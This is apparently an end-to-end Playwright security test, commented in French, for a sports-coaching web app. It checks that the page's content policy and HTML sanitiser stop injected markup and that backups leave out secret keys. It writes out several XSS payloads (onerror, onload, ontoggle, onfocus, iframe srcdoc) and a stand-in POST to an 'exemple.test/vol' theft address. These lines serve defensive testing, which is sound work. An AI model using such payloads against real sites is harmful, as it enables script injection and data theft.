# Sécurité dans un vrai navigateur : la règle de la page (CSP) et la barrière HTML arrêtent un texte piégé, sans gêner l'appli.
import json, os, re, subprocess
from playwright.sync_api import sync_playwright
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__))); PORT = 8957; U = f'http://127.0.0.1:{PORT}/index.html'
INIT = re.search(r'INIT = """(.*?)"""', open(os.path.join(ROOT, 'tests', 'e2e_coach.py')).read(), re.S).group(1)
srv = subprocess.Popen(['node', os.path.join(ROOT, 'tests', 'dev-server.mjs'), str(PORT)], stdout=subprocess.PIPE); srv.stdout.readline(); ok = 0
def check(n, c):
    global ok
    if not c: print('✗', n); raise SystemExit(1)
    ok += 1; print('✓', n)
try:
    with sync_playwright() as p:
        b = p.chromium.launch(); cx = b.new_context(viewport={'width': 390, 'height': 844}); cx.route(lambda u: '127.0.0.1' not in u, lambda r: r.abort()); g = cx.new_page(); E = []; V = []
        g.on('pageerror', lambda e: E.append(str(e))); g.on('console', lambda m: V.append(m.text) if 'Content Security Policy' in m.text else None)
        g.goto(U); g.wait_for_timeout(1500); g.evaluate(INIT, ['Test', f'http://127.0.0.1:{PORT}'])
        for v in ['home', 'sante', 'sports', 'programmes', 'profil', 'coach', 'moncoach']: g.evaluate('v => go(v)', v); g.wait_for_timeout(250)
        check('tous les écrans principaux sans blocage ni erreur', not V and not E)
        g.evaluate("""() => { window.HACK = 0; const X = ['<img src=q onerror="HACK++">', '<svg onload="HACK++"></svg>', '<details open ontoggle="HACK++">a</details>', '<input autofocus onfocus="HACK++">', '<iframe srcdoc="<script>parent.HACK++<\\/script>"></iframe>'];
          const d = document.body.appendChild(document.createElement('div')); X.forEach(x => { const e = d.appendChild(document.createElement('div')); e.innerHTML = '<b onclick="this.dataset.k=1">garde</b>' + x; const f = d.appendChild(document.createElement('div')); f.insertAdjacentHTML('beforeend', x); const o = d.appendChild(document.createElement('div')); o.outerHTML = '<p>' + x + '</p>'; }); d.id = 'piege'; }""")
        g.wait_for_timeout(700); check('texte piégé : rien ne s’exécute', g.evaluate('HACK') == 0 and g.locator('#piege iframe').count() == 0)
        g.evaluate("document.querySelector('#piege b').click()"); check('les boutons autour marchent toujours', g.evaluate("document.querySelector('#piege b').dataset.k") == '1')
        g.evaluate("document.getElementById('piege').remove()")
        g.evaluate("""() => { const s = document.createElement('script'); s.textContent = 'window.HACK = 9'; document.head.appendChild(s); const t = document.createElement('script'); t.src = 'https://exemple.test/x.js'; document.head.appendChild(t); }"""); g.wait_for_timeout(300)
        check('script étranger refusé par la page', g.evaluate('HACK') == 0 and len(V) >= 2)
        check('envoi vers une adresse inconnue refusé', g.evaluate("fetch('https://exemple.test/vol', { method: 'POST', body: 'x' }).then(() => 0).catch(() => 1)") == 1 and any('exemple.test/vol' in v for v in V)); V.clear()
        for f in ['vendor/jspdf.js', 'vendor/qrgen.min.js', 'vendor/jsqr.min.js']: g.evaluate('f => loadVendor(f)', f)
        g.evaluate('loadMap()'); check('PDF, QR code et carte se chargent', g.evaluate("!!(window.jspdf && window.qrcode && window.jsQR && window.maplibregl && window.mlcontour)") and not V)
        # sauvegarde sans mot de passe
        g.evaluate("""() => { S.adminKey = 'CLE-ADMIN'; S.social = { uid: 'u'.repeat(24), key: 'CLE-AMIS', pseudo: 'T' }; S.coach = { space: { id: 'ABCDEFGH', k: 'CLE-COACH', n: 'Marc' }, notes: { x: 'note' } }; S.strava = { k: 'CLE-STRAVA' }; S.sessions = [{ id: 'a', date: ymd(new Date()), sport: 'muscu', nom: 'Jambes', dur: 40, rpe: 7, items: [] }]; save(); navigator.canShare = null; bkChoose(); }""")
        g.wait_for_timeout(700); t = g.inner_text('#sheetBg'); check('ce qui manque sans mot de passe est écrit avant', 'ton espace coach' in t and 'renvoyer ton code' in t)
        if os.environ.get('SHOTS'): g.screenshot(path=os.path.join(os.environ['SHOTS'], 'v252-sauvegarde.png'))
        with g.expect_download() as dl: g.click("#sheetBg button:has-text('Sans mot de passe')")
        f = open(dl.value.path(), encoding='utf8').read(); check('fichier sans mot de passe : aucune clé, séances présentes', 'CLE-' not in f and 'Jambes' in f and 'note' in f)
        g.evaluate("""async o => { window.ask = async () => true; S.sessions = []; await importObj(o); }""", json.loads(f)); check('restauré sur le même téléphone : séances revenues, liens gardés', g.evaluate("S.sessions.length === 1 && S.coach.space.k === 'CLE-COACH' && S.social.key === 'CLE-AMIS' && S.strava.k === 'CLE-STRAVA'"))
        g.evaluate("""async o => { ['adminKey', 'social', 'strava', 'coach'].forEach(k => delete S[k]); await importObj(o); go('coach'); go('moncoach'); go('sports', { t: 'amis' }); }""", json.loads(f)); g.wait_for_timeout(400); check('restauré sur un nouveau téléphone : tout s’ouvre, notes du coach gardées', g.evaluate("S.coach.notes.x === 'note' && !S.social") and not E)
        g.evaluate("""() => { S.coach = { space: { id: 'ABCDEFGH', k: 'CLE-COACH', n: 'Marc' } }; save(); bkChoose(); }"""); g.fill('#bkP', 'motdepasse1'); g.fill('#bkP2', 'motdepasse1')
        with g.expect_download() as dl: g.click("#sheetBg button:has-text('Chiffrer')")
        e = open(dl.value.path(), encoding='utf8').read(); check('fichier avec mot de passe : illisible sans lui, complet avec', 'Jambes' not in e and g.evaluate("async o => (await bkOpen(o, 'motdepasse1')).coach.space.k", json.loads(e)) == 'CLE-COACH')
        check('aucune erreur', not E); b.close(); print(f'\n{ok} vérifications de sécurité réussies')
finally: srv.kill()
